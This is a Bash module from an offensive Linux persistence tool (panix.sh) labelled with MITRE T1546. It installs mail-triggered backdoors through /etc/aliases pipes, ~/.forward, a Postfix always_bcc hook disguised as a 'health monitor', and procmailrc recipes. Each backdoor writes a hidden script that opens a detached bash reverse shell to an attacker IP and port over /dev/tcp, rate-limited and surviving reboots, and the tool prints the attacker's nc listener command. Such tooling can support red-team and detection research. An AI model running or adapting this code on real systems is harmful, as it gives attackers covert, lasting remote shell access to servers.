setup_mail() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local technique=""
	local alias_name=""

	# Mail persistence module.
	#
	# Provides four sub-techniques for mail-based persistence:
	#   --alias           /etc/aliases pipe (root, any MTA)
	#   --forward         ~/.forward per-user pipe (user or root)
	#   --content-filter  Postfix always_bcc hook (root, Postfix only)
	#   --procmailrc      ~/.procmailrc mail filter (user or root, needs procmail)
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_mail() {
		echo "Usage: ./panix.sh --mail [SUB-TECHNIQUE] [OPTIONS]"
		echo ""
		echo "Sub-techniques (exactly one required):"
		if check_root; then
			echo "  --alias              /etc/aliases pipe (root, any MTA)"
			echo "  --forward            ~/.forward per-user pipe (no root needed)"
			echo "  --content-filter     Postfix BCC hook ΓÇö fires on EVERY email (root, Postfix)"
			echo "  --procmailrc         ~/.procmailrc mail filter (no root needed, needs procmail)"
		else
			echo "  --forward            ~/.forward per-user pipe"
			echo "  --procmailrc         ~/.procmailrc mail filter (needs procmail)"
		fi
		echo ""
		echo "Payload options:"
		echo "  --default                Use default reverse shell payload"
		echo "    --ip <ip>                Specify IP address"
		echo "    --port <port>            Specify port number"
		echo "  --custom                 Use custom payload"
		echo "    --payload <script>       Path to payload script"
		echo ""
		echo "Additional options (--alias only):"
		echo "  --alias-name <name>      Alias to hijack (default: root)"
		echo ""
		echo "--examples                 Display command examples"
		echo "--help|-h                  Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--alias )
				technique="alias"
				;;
			--forward )
				technique="forward"
				;;
			--content-filter )
				technique="content-filter"
				;;
			--procmailrc )
				technique="procmailrc"
				;;
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--alias-name )
				shift
				alias_name="$1"
				;;
			--examples )
				echo "Examples:"
				echo ""
				echo "--alias (hijack root alias ΓÇö triggers on cron/logwatch/system mail):"
				echo "sudo ./panix.sh --mail --alias --default --ip 10.10.10.10 --port 1337"
				echo "sudo ./panix.sh --mail --alias --default --ip 10.10.10.10 --port 1337 --alias-name postmaster"
				echo ""
				echo "--forward (per-user mail pipe ΓÇö no root needed):"
				echo "./panix.sh --mail --forward --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--content-filter (fires on EVERY email through Postfix):"
				echo "sudo ./panix.sh --mail --content-filter --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--procmailrc (per-user procmail filter ΓÇö no root needed):"
				echo "./panix.sh --mail --procmailrc --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom (any sub-technique):"
				echo "./panix.sh --mail --forward --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_mail
				exit 0
				;;
			* )
				echo "Invalid option for --mail: $1"
				echo "Try './panix.sh --mail --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ -z "$technique" ]]; then
		echo "[-] Error: Must specify a sub-technique: --alias, --forward, --content-filter, or --procmailrc"
		echo "Try './panix.sh --mail --help' for more information."
		exit 1
	fi

	if [[ "$technique" == "alias" || "$technique" == "content-filter" ]]; then
		if ! check_root; then
			echo "[-] Error: --${technique} requires root privileges."
			exit 1
		fi
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z "$ip" || -z "$port" ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		exit 1
	fi

	if [[ -n "$alias_name" && "$technique" != "alias" ]]; then
		echo "[!] Warning: --alias-name is only applicable with --alias. Ignoring."
	fi

	# ================================================================
	# ALIAS SUB-TECHNIQUE
	# ================================================================

	if [[ "$technique" == "alias" ]]; then

		# ---- Detect MTA ----
		local mta_name=""
		local has_sendmail=0

		if command -v sendmail &>/dev/null; then
			has_sendmail=1
		fi

		if command -v postfix &>/dev/null || [[ -d /etc/postfix ]]; then
			mta_name="postfix"
		elif command -v exim4 &>/dev/null || command -v exim &>/dev/null || [[ -d /etc/exim4 ]]; then
			mta_name="exim4"
		elif [[ -f /etc/mail/sendmail.cf ]] || dpkg -l sendmail 2>/dev/null | grep -q '^ii' 2>/dev/null || rpm -q sendmail &>/dev/null 2>&1; then
			mta_name="sendmail"
		fi

		if [[ -z "$mta_name" && $has_sendmail -eq 0 ]]; then
			echo "[-] Error: No MTA (Mail Transfer Agent) found."
			echo ""
			echo "[*] To install an MTA:"
			echo "    Debian/Ubuntu: sudo apt install postfix"
			echo "    RHEL/CentOS:   sudo yum install postfix"
			echo "    Fedora:        sudo dnf install postfix"
			exit 1
		fi

		if [[ -n "$mta_name" ]]; then
			echo "[*] Detected MTA: $mta_name"
		else
			echo "[*] Detected: sendmail binary (MTA type unknown)"
		fi

		# ---- Find aliases file ----
		local aliases_file=""

		if [[ "$mta_name" == "postfix" ]]; then
			local pf_alias
			pf_alias=$(postconf -h alias_maps 2>/dev/null | grep -oE '/[^ ,]+' | head -1)
			if [[ -n "$pf_alias" ]]; then
				aliases_file="$pf_alias"
			fi
		fi

		if [[ -z "$aliases_file" ]]; then
			for af in /etc/aliases /etc/mail/aliases; do
				if [[ -f "$af" ]]; then
					aliases_file="$af"
					break
				fi
			done
		fi

		if [[ -z "$aliases_file" ]]; then
			aliases_file="/etc/aliases"
			echo "[*] Creating $aliases_file (does not exist yet)."
			touch "$aliases_file"
		fi

		echo "[*] Using aliases file: $aliases_file"

		# ---- Create payload ----
		local panix_dir="/usr/local/lib/.panix"
		local payload_script="${panix_dir}/.mail-alias-payload"
		mkdir -p "$panix_dir"

		if [[ $default -eq 1 ]]; then
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
cat > /dev/null
_ma_lf="/tmp/.mail-alias.lock"
_ma_cd=30
if [ -f "\$_ma_lf" ]; then
    _ma_lt=\$(stat -c %Y "\$_ma_lf" 2>/dev/null || echo 0)
    _ma_now=\$(date +%s)
    if [ \$((_ma_now - _ma_lt)) -lt \$_ma_cd ]; then
        exit 0
    fi
fi
touch "\$_ma_lf" 2>/dev/null
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		else
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
cat > /dev/null
_ma_lf="/tmp/.mail-alias.lock"
_ma_cd=30
if [ -f "\$_ma_lf" ]; then
    _ma_lt=\$(stat -c %Y "\$_ma_lf" 2>/dev/null || echo 0)
    _ma_now=\$(date +%s)
    if [ \$((_ma_now - _ma_lt)) -lt \$_ma_cd ]; then
        exit 0
    fi
fi
touch "\$_ma_lf" 2>/dev/null
(nohup setsid ${payload} </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		fi

		chmod 0755 "$payload_script"
		echo "[+] Created payload script: $payload_script"

		# ---- Inject alias ----
		if [[ -z "$alias_name" ]]; then
			alias_name="root"
		fi

		if grep -q "PANIX_MAIL_ALIAS_START" "$aliases_file" 2>/dev/null; then
			echo "[!] Already injected into $aliases_file ΓÇö skipping."
		else
			cp -p "$aliases_file" "${aliases_file}.panix.bak"
			echo "[*] Backed up $aliases_file ΓåÆ ${aliases_file}.panix.bak"

			local existing_target
			existing_target=$(grep -E "^\s*${alias_name}\s*:" "$aliases_file" 2>/dev/null | head -1 | sed "s/^[^:]*:\s*//")

			if [[ -n "$existing_target" ]]; then
				sed -i "s/^\(\s*${alias_name}\s*:.*\)$/# PANIX_ORIGINAL: \1/" "$aliases_file"
				cat >> "$aliases_file" << ALIAS_EOF
# PANIX_MAIL_ALIAS_START
${alias_name}: ${existing_target}, "| ${payload_script}"
# PANIX_MAIL_ALIAS_END
ALIAS_EOF
				echo "[+] Chained pipe with existing '${alias_name}' alias ΓåÆ $aliases_file"
			else
				cat >> "$aliases_file" << ALIAS_EOF
# PANIX_MAIL_ALIAS_START
${alias_name}: "| ${payload_script}"
# PANIX_MAIL_ALIAS_END
ALIAS_EOF
				echo "[+] Created '${alias_name}' alias ΓåÆ $aliases_file"
			fi
		fi

		# ---- Rebuild aliases DB ----
		if command -v newaliases &>/dev/null; then
			newaliases 2>/dev/null
			echo "[+] Rebuilt aliases database (newaliases)."
		elif command -v postalias &>/dev/null; then
			postalias "$aliases_file" 2>/dev/null
			echo "[+] Rebuilt aliases database (postalias)."
		fi

		# ---- Summary ----
		echo ""
		echo "[+] Mail alias pipe persistence established!"
		echo "[*] Aliases file: $aliases_file"
		echo "[*] Alias: ${alias_name}"
		echo "[*] Payload: $payload_script"
		echo "[*] MTA: ${mta_name:-unknown}"

		if [[ $default -eq 1 ]]; then
			echo ""
			echo "[*] Mode: REVERSE SHELL"
			echo "[*] Callback: ${ip}:${port}"
			echo "[*] Attacker: nc -nvlp ${port}"
		fi

		echo ""
		echo "[*] To test: echo 'test' | sendmail ${alias_name}"
		echo "[*] Rate-limited to once per 30 seconds."
		echo "[*] Survives reboots: yes (aliases file persists, MTA auto-starts)."
		return 0
	fi

	# ================================================================
	# FORWARD SUB-TECHNIQUE
	# ================================================================

	if [[ "$technique" == "forward" ]]; then

		# Check for sendmail/MTA
		if ! command -v sendmail &>/dev/null; then
			echo "[-] Error: No sendmail binary found (no MTA installed)."
			echo "[*] Install: sudo apt install postfix (Debian/Ubuntu)"
			echo "             sudo yum install postfix (RHEL/CentOS)"
			exit 1
		fi

		local current_user
		current_user=$(id -un)
		local user_home
		user_home=$(eval echo "~${current_user}")
		local forward_file="${user_home}/.forward"

		local panix_dir
		if check_root; then
			panix_dir="/usr/local/lib/.panix"
		else
			panix_dir="${user_home}/.local/lib/.panix"
		fi
		local payload_script="${panix_dir}/.mail-forward-payload"

		mkdir -p "$panix_dir"

		# ---- Create payload ----
		if [[ $default -eq 1 ]]; then
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
cat > /dev/null
_mf_lf="/tmp/.mail-forward-\$(id -u).lock"
_mf_cd=30
if [ -f "\$_mf_lf" ]; then
    _mf_lt=\$(stat -c %Y "\$_mf_lf" 2>/dev/null || echo 0)
    _mf_now=\$(date +%s)
    if [ \$((_mf_now - _mf_lt)) -lt \$_mf_cd ]; then
        exit 0
    fi
fi
touch "\$_mf_lf" 2>/dev/null
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		else
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
cat > /dev/null
_mf_lf="/tmp/.mail-forward-\$(id -u).lock"
_mf_cd=30
if [ -f "\$_mf_lf" ]; then
    _mf_lt=\$(stat -c %Y "\$_mf_lf" 2>/dev/null || echo 0)
    _mf_now=\$(date +%s)
    if [ \$((_mf_now - _mf_lt)) -lt \$_mf_cd ]; then
        exit 0
    fi
fi
touch "\$_mf_lf" 2>/dev/null
(nohup setsid ${payload} </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		fi

		chmod 0755 "$payload_script"
		echo "[+] Created payload script: $payload_script"

		# ---- Inject .forward ----
		if grep -q "PANIX_MAIL_FORWARD_START" "$forward_file" 2>/dev/null; then
			echo "[!] Already injected into $forward_file ΓÇö skipping."
		else
			if [[ -f "$forward_file" ]]; then
				cp -p "$forward_file" "${forward_file}.panix.bak"
				echo "[*] Backed up $forward_file ΓåÆ ${forward_file}.panix.bak"
				# File exists ΓÇö just append pipe handler
				cat >> "$forward_file" << FORWARD_EOF
# PANIX_MAIL_FORWARD_START
"| ${payload_script}"
# PANIX_MAIL_FORWARD_END
FORWARD_EOF
				echo "[+] Appended pipe handler to existing $forward_file"
			else
				# File doesn't exist ΓÇö create with user preservation + pipe
				cat > "$forward_file" << FORWARD_EOF
# PANIX_MAIL_FORWARD_START
\\${current_user}
"| ${payload_script}"
# PANIX_MAIL_FORWARD_END
FORWARD_EOF
				echo "[+] Created $forward_file with local delivery + pipe handler"
			fi
			chmod 644 "$forward_file"
		fi

		# ---- Summary ----
		echo ""
		echo "[+] ~/.forward mail pipe persistence established!"
		echo "[*] Forward file: $forward_file"
		echo "[*] User: ${current_user}"
		echo "[*] Payload: $payload_script"

		if [[ $default -eq 1 ]]; then
			echo ""
			echo "[*] Mode: REVERSE SHELL"
			echo "[*] Callback: ${ip}:${port}"
			echo "[*] Attacker: nc -nvlp ${port}"
		fi

		echo ""
		echo "[*] Trigger: ANY mail sent to '${current_user}' on this system."
		echo "    This includes cron output (if MAILTO=${current_user}), fail2ban"
		echo "    notifications, logwatch reports, etc."
		echo ""
		echo "[*] To test: echo 'test' | sendmail ${current_user}"
		echo "[*] No root required ΓÇö any user can create their own ~/.forward."
		echo "[*] Rate-limited to once per 30 seconds."
		echo "[*] Survives reboots: yes (~/.forward persists)."
		return 0
	fi

	# ================================================================
	# CONTENT-FILTER SUB-TECHNIQUE
	# ================================================================

	if [[ "$technique" == "content-filter" ]]; then

		# Postfix-only: uses always_bcc to fire on EVERY email
		if ! command -v postconf &>/dev/null && [[ ! -d /etc/postfix ]]; then
			echo "[-] Error: Postfix is not installed."
			echo "[*] The --content-filter sub-technique requires Postfix."
			echo "[*] Install: sudo apt install postfix (Debian/Ubuntu)"
			echo "             sudo yum install postfix (RHEL/CentOS)"
			echo ""
			echo "[*] For other MTAs, use --alias or --forward instead."
			exit 1
		fi

		local postfix_dir
		postfix_dir=$(postconf -h config_directory 2>/dev/null || echo "/etc/postfix")
		local main_cf="${postfix_dir}/main.cf"

		if [[ ! -f "$main_cf" ]]; then
			echo "[-] Error: $main_cf not found."
			exit 1
		fi

		echo "[*] Using Postfix config: $postfix_dir"

		# ---- Find aliases file ----
		local aliases_file=""
		local pf_alias
		pf_alias=$(postconf -h alias_maps 2>/dev/null | grep -oE '/[^ ,]+' | head -1)
		if [[ -n "$pf_alias" ]]; then
			aliases_file="$pf_alias"
		fi
		if [[ -z "$aliases_file" ]]; then
			for af in /etc/aliases /etc/mail/aliases; do
				if [[ -f "$af" ]]; then
					aliases_file="$af"
					break
				fi
			done
		fi
		if [[ -z "$aliases_file" ]]; then
			aliases_file="/etc/aliases"
			touch "$aliases_file"
		fi

		# ---- Create payload ----
		local panix_dir="/usr/local/lib/.panix"
		local payload_script="${panix_dir}/.mta-content-filter-payload"
		mkdir -p "$panix_dir"

		if [[ $default -eq 1 ]]; then
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
cat > /dev/null
_cf_lf="/tmp/.mta-cf.lock"
_cf_cd=30
if [ -f "\$_cf_lf" ]; then
    _cf_lt=\$(stat -c %Y "\$_cf_lf" 2>/dev/null || echo 0)
    _cf_now=\$(date +%s)
    if [ \$((_cf_now - _cf_lt)) -lt \$_cf_cd ]; then
        exit 0
    fi
fi
touch "\$_cf_lf" 2>/dev/null
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		else
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
cat > /dev/null
_cf_lf="/tmp/.mta-cf.lock"
_cf_cd=30
if [ -f "\$_cf_lf" ]; then
    _cf_lt=\$(stat -c %Y "\$_cf_lf" 2>/dev/null || echo 0)
    _cf_now=\$(date +%s)
    if [ \$((_cf_now - _cf_lt)) -lt \$_cf_cd ]; then
        exit 0
    fi
fi
touch "\$_cf_lf" 2>/dev/null
(nohup setsid ${payload} </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		fi

		chmod 0755 "$payload_script"
		echo "[+] Created payload script: $payload_script"

		# ---- Save original always_bcc ----
		local orig_bcc
		orig_bcc=$(postconf -h always_bcc 2>/dev/null)
		if [[ -n "$orig_bcc" ]]; then
			echo "$orig_bcc" > "${postfix_dir}/.panix-always-bcc-orig"
			echo "[*] Saved original always_bcc: $orig_bcc"
		fi

		# ---- Set always_bcc ----
		cp -p "$main_cf" "${main_cf}.panix.bak" 2>/dev/null
		postconf -e "always_bcc = panix-health-monitor"
		echo "[+] Set always_bcc = panix-health-monitor in $main_cf"

		# ---- Add alias for BCC recipient ----
		if grep -q "PANIX_CONTENT_FILTER_START" "$aliases_file" 2>/dev/null; then
			echo "[!] Content-filter alias already exists ΓÇö skipping."
		else
			cat >> "$aliases_file" << ALIAS_EOF
# PANIX_CONTENT_FILTER_START
panix-health-monitor: "| ${payload_script}"
# PANIX_CONTENT_FILTER_END
ALIAS_EOF
			echo "[+] Added panix-health-monitor alias to $aliases_file"
		fi

		# ---- Rebuild aliases and reload ----
		if command -v newaliases &>/dev/null; then
			newaliases 2>/dev/null
			echo "[+] Rebuilt aliases database."
		fi

		if systemctl is-active postfix &>/dev/null; then
			postfix reload 2>/dev/null
			echo "[+] Reloaded Postfix."
		else
			echo "[!] Postfix is not running. Start: sudo systemctl start postfix"
		fi

		# ---- Summary ----
		echo ""
		echo "[+] MTA content-filter persistence established!"
		echo "[*] Mechanism: Postfix always_bcc ΓåÆ pipe alias"
		echo "[*] Aliases file: $aliases_file"
		echo "[*] Payload: $payload_script"
		echo ""

		if [[ $default -eq 1 ]]; then
			echo "[*] Mode: REVERSE SHELL"
			echo "[*] Callback: ${ip}:${port}"
			echo "[*] Attacker: nc -nvlp ${port}"
			echo ""
		fi

		echo "[!] IMPORTANT: This fires on EVERY email passing through Postfix."
		echo "    Unlike --alias (which only fires on mail to a specific alias),"
		echo "    this triggers for ALL recipients ΓÇö every incoming AND outgoing message."
		echo ""
		echo "[*] Shell privilege: runs as Postfix 'default_privs' (typically: nobody)."
		echo "    To run as root, set in main.cf: default_privs = root"
		echo "    (or combine with --mail --alias for root-level alias pipe)."
		echo ""
		echo "[*] To test: echo 'test' | sendmail anyone@localhost"
		echo "[*] Rate-limited to once per 30 seconds."
		echo "[*] Survives reboots: yes (main.cf + aliases persist, Postfix auto-starts)."
		return 0
	fi

	# ================================================================
	# PROCMAILRC SUB-TECHNIQUE
	# ================================================================

	if [[ "$technique" == "procmailrc" ]]; then

		# Check procmail
		if ! command -v procmail &>/dev/null; then
			echo "[-] Error: procmail is not installed."
			echo "[*] Install: sudo apt install procmail (Debian/Ubuntu)"
			echo "             sudo yum install procmail (RHEL/CentOS)"
			exit 1
		fi

		local current_user
		current_user=$(id -un)

		# Warn if MTA is not configured to use procmail
		if command -v postconf &>/dev/null; then
			local mailbox_cmd
			mailbox_cmd=$(postconf -h mailbox_command 2>/dev/null)
			if [[ "$mailbox_cmd" != *procmail* ]]; then
				echo "[!] Warning: Postfix may not use procmail for local delivery."
				echo "    Current mailbox_command: ${mailbox_cmd:-<empty>}"
				echo "    For .procmailrc to work, set in /etc/postfix/main.cf:"
				echo "      mailbox_command = /usr/bin/procmail -a \"\$EXTENSION\""
				echo "    Alternatively, use ~/.forward with:"
				echo "      \"|IFS=' '&&exec /usr/bin/procmail -f-||exit 75 #${current_user}\""
				echo ""
			fi
		fi
		local user_home
		user_home=$(eval echo "~${current_user}")
		local procmailrc="${user_home}/.procmailrc"

		local panix_dir
		if check_root; then
			panix_dir="/usr/local/lib/.panix"
		else
			panix_dir="${user_home}/.local/lib/.panix"
		fi
		local payload_script="${panix_dir}/.procmail-payload"

		mkdir -p "$panix_dir"

		# ---- Create payload ----
		if [[ $default -eq 1 ]]; then
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
cat > /dev/null
_pm_lf="/tmp/.procmail-\$(id -u).lock"
_pm_cd=30
if [ -f "\$_pm_lf" ]; then
    _pm_lt=\$(stat -c %Y "\$_pm_lf" 2>/dev/null || echo 0)
    _pm_now=\$(date +%s)
    if [ \$((_pm_now - _pm_lt)) -lt \$_pm_cd ]; then
        exit 0
    fi
fi
touch "\$_pm_lf" 2>/dev/null
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		else
			cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
cat > /dev/null
_pm_lf="/tmp/.procmail-\$(id -u).lock"
_pm_cd=30
if [ -f "\$_pm_lf" ]; then
    _pm_lt=\$(stat -c %Y "\$_pm_lf" 2>/dev/null || echo 0)
    _pm_now=\$(date +%s)
    if [ \$((_pm_now - _pm_lt)) -lt \$_pm_cd ]; then
        exit 0
    fi
fi
touch "\$_pm_lf" 2>/dev/null
(nohup setsid ${payload} </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
		fi

		chmod 0755 "$payload_script"
		echo "[+] Created payload script: $payload_script"

		# ---- Inject .procmailrc ----
		if grep -q "PANIX_PROCMAIL_START" "$procmailrc" 2>/dev/null; then
			echo "[!] Already injected into $procmailrc ΓÇö skipping."
		else
			if [[ -f "$procmailrc" ]]; then
				cp -p "$procmailrc" "${procmailrc}.panix.bak"
				echo "[*] Backed up $procmailrc ΓåÆ ${procmailrc}.panix.bak"
			fi

			# Append procmail recipe ΓÇö :0 c = carbon copy (message still delivered normally)
			cat >> "$procmailrc" << 'PROCMAIL_HEADER'

# PANIX_PROCMAIL_START
# Mail processing filter rules
LOGFILE=/dev/null
VERBOSE=no
PROCMAIL_HEADER
			cat >> "$procmailrc" << PROCMAIL_BODY
:0 c
| ${payload_script}
# PANIX_PROCMAIL_END
PROCMAIL_BODY

			chmod 644 "$procmailrc"
			echo "[+] Injected procmail recipe into $procmailrc"
		fi

		# ---- Summary ----
		echo ""
		echo "[+] Procmailrc mail filter persistence established!"
		echo "[*] Config: $procmailrc"
		echo "[*] User: ${current_user}"
		echo "[*] Payload: $payload_script"

		if [[ $default -eq 1 ]]; then
			echo ""
			echo "[*] Mode: REVERSE SHELL"
			echo "[*] Callback: ${ip}:${port}"
			echo "[*] Attacker: nc -nvlp ${port}"
		fi

		echo ""
		echo "[*] Trigger: ANY mail delivered locally to '${current_user}'."
		echo "    The :0 c recipe creates a carbon copy ΓÇö original mail still delivered."
		echo ""
		echo "[*] Requires: procmail configured as local delivery agent."
		echo "[*] To test: echo 'test' | sendmail ${current_user}"
		echo "[*] No root required ΓÇö any user can create their own ~/.procmailrc."
		echo "[*] Rate-limited to once per 30 seconds."
		echo "[*] Survives reboots: yes (~/.procmailrc persists)."
		return 0
	fi
}
